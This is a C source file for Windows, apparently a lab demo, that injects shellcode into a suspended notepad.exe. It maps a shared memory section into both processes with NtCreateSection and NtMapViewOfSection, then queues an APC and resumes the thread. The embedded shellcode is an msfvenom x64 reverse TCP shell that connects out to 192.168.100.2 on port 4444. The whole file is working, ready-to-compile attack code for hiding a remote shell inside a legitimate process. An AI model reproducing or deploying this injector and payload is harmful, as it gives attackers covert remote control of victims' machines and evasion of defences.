#include <windows.h>
#include <stdio.h>
#include <winternl.h>

#pragma comment(lib, "ntdll.lib")  // Link against ntdll.lib for NtCreateSection and NtMapViewOfSection

// Declarations for ntdll functions (resolved by the linker via ntdll.lib)
extern NTSTATUS NTAPI NtCreateSection(PHANDLE, ULONG, POBJECT_ATTRIBUTES, PLARGE_INTEGER, ULONG, ULONG, HANDLE);
extern NTSTATUS NTAPI NtMapViewOfSection(HANDLE, HANDLE, PVOID*, ULONG_PTR, SIZE_T, PLARGE_INTEGER, PSIZE_T, DWORD, ULONG, ULONG);

// msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.100.2 LPORT=4444 -e x86/xor -f c -v SHELLCODE
unsigned char shellcode[] =
"\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x49\xbe\x77\x73\x32\x5f\x33"
"\x32\x00\x00\x41\x56\x49\x89\xe6\x48\x81\xec\xa0\x01\x00"
"\x00\x49\x89\xe5\x49\xbc\x02\x00\x11\x5c\xc0\xa8\x64\x02"
"\x41\x54\x49\x89\xe4\x4c\x89\xf1\x41\xba\x4c\x77\x26\x07"
"\xff\xd5\x4c\x89\xea\x68\x01\x01\x00\x00\x59\x41\xba\x29"
"\x80\x6b\x00\xff\xd5\x50\x50\x4d\x31\xc9\x4d\x31\xc0\x48"
"\xff\xc0\x48\x89\xc2\x48\xff\xc0\x48\x89\xc1\x41\xba\xea"
"\x0f\xdf\xe0\xff\xd5\x48\x89\xc7\x6a\x10\x41\x58\x4c\x89"
"\xe2\x48\x89\xf9\x41\xba\x99\xa5\x74\x61\xff\xd5\x48\x81"
"\xc4\x40\x02\x00\x00\x49\xb8\x63\x6d\x64\x00\x00\x00\x00"
"\x00\x41\x50\x41\x50\x48\x89\xe2\x57\x57\x57\x4d\x31\xc0"
"\x6a\x0d\x59\x41\x50\xe2\xfc\x66\xc7\x44\x24\x54\x01\x01"
"\x48\x8d\x44\x24\x18\xc6\x00\x68\x48\x89\xe6\x56\x50\x41"
"\x50\x41\x50\x41\x50\x49\xff\xc0\x41\x50\x49\xff\xc8\x4d"
"\x89\xc1\x4c\x89\xc1\x41\xba\x79\xcc\x3f\x86\xff\xd5\x48"
"\x31\xd2\x48\xff\xca\x8b\x0e\x41\xba\x08\x87\x1d\x60\xff"
"\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd\x9d\xff\xd5"
"\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0\x75\x05\xbb"
"\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff\xd5";

// Create a notepad process in a suspended state and return the process handle and thread handle
void CreateNotepadProcess(HANDLE* hProcess, HANDLE* hThread) {
	STARTUPINFO si;
	PROCESS_INFORMATION pi;
	ZeroMemory(&si, sizeof(si));
	si.cb = sizeof(si);
	ZeroMemory(&pi, sizeof(pi));

	wchar_t cmd[] = L"notepad.exe"; // need to use wide char for CreateProcessW

	if (!CreateProcess(NULL, cmd, NULL, NULL, FALSE, CREATE_SUSPENDED, NULL, NULL, &si, &pi)) {
		printf("[-] CreateProcess failed (%lu).\n", GetLastError());
		return;
	}
	*hProcess = pi.hProcess;
	*hThread = pi.hThread;
	printf("[+] Created suspended notepad.exe (PID: %lu)\n", pi.dwProcessId);
	getchar();
}

// Create Section using NtCreateSection
void CreateSection(HANDLE* hSection, SIZE_T sizeOfSection) {
	NTSTATUS status;
	// Use a proper LARGE_INTEGER instead of casting SIZE_T*
	LARGE_INTEGER secSize;
	secSize.QuadPart = (LONGLONG)sizeOfSection;

	status = NtCreateSection(
		hSection,
		SECTION_MAP_READ | SECTION_MAP_WRITE | SECTION_MAP_EXECUTE,
		NULL,
		&secSize,
		PAGE_EXECUTE_READWRITE,
		SEC_COMMIT,
		NULL
	);

	if (!NT_SUCCESS(status)) {
		printf("[-] NtCreateSection failed: 0x%08lX\n", status);
		*hSection = NULL;
		return;
	}
	printf("[+] Section created successfully\n");
	getchar();
}

// Map a view of the section into a given process
void MapSectionToProcess(HANDLE hSection, HANDLE hProcess, PVOID* baseAddress, SIZE_T* viewSize) {
	NTSTATUS status;
	*baseAddress = NULL;

	status = NtMapViewOfSection(
		hSection,
		hProcess,
		baseAddress,
		0,
		0,
		NULL,
		viewSize,
		2,  // ViewUnmap
		0,
		PAGE_EXECUTE_READWRITE
	);

	if (!NT_SUCCESS(status)) {
		printf("[-] NtMapViewOfSection failed: 0x%08lX\n", status);
		return;
	}
	printf("[+] Section mapped at: %p\n", *baseAddress);
	getchar();
}

int main() {
	HANDLE hSection = NULL;
	HANDLE hProcess = NULL;
	HANDLE hThread = NULL;
	PVOID localBase = NULL;
	PVOID remoteBase = NULL;
	SIZE_T viewSize = 0;

	// Create a shared section big enough for the shellcode
	printf("[*] Creating section...\n");
	getchar();
	CreateSection(&hSection, sizeof(shellcode));
	if (hSection == NULL) return -1;

	// Map the section into THIS (local) process so we can write into it
	printf("[*] Mapping section into local process\n");
	getchar();
	viewSize = sizeof(shellcode);
	MapSectionToProcess(hSection, GetCurrentProcess(), &localBase, &viewSize);
	if (localBase == NULL) return -1;

	// Copy shellcode into the local view (shared memory = visible in remote mapping too)
	printf("[*] Writing shellcode into the shared section...\n");
	memcpy(localBase, shellcode, sizeof(shellcode));
	printf("[+] Shellcode written (%zu bytes)\n", sizeof(shellcode));
	getchar();

	// Create a suspended notepad process
	printf("[*] Creating suspended notepad process...\n");
	CreateNotepadProcess(&hProcess, &hThread);
	if (hProcess == NULL || hThread == NULL) return -1;
	printf("Current process handle: %p, thread handle: %p\n", hProcess, hThread);
	getchar();


	// Map the SAME section into the remote (notepad) process
	printf("[*] Mapping section into remote process...\n");
	getchar();
	viewSize = sizeof(shellcode);
	MapSectionToProcess(hSection, hProcess, &remoteBase, &viewSize);
	if (remoteBase == NULL) return -1;

	// Queue an APC on the suspended thread — it runs when the thread resumes
	printf("[*] Queuing APC to remote thread...\n");
	if (!QueueUserAPC((PAPCFUNC)remoteBase, hThread, 0)) { // queue the remote base address of the shared section (where shellcode is) as the APC function
		printf("[-] QueueUserAPC failed (%lu)\n", GetLastError());
		return -1;
	}
	printf("[+] APC queued, will be triggering when the thread will enter Alterable state\n");
	getchar();


	// Resume the thread to trigger execution - enter in alterable state and APC is triggered
	printf("[*] Resuming thread...\n");
	getchar();
	ResumeThread(hThread);
	printf("[+] Thread resumed\n");
	getchar();


	// Cleanup handles
	CloseHandle(hThread);
	CloseHandle(hProcess);
	CloseHandle(hSection);

	return 0;
}
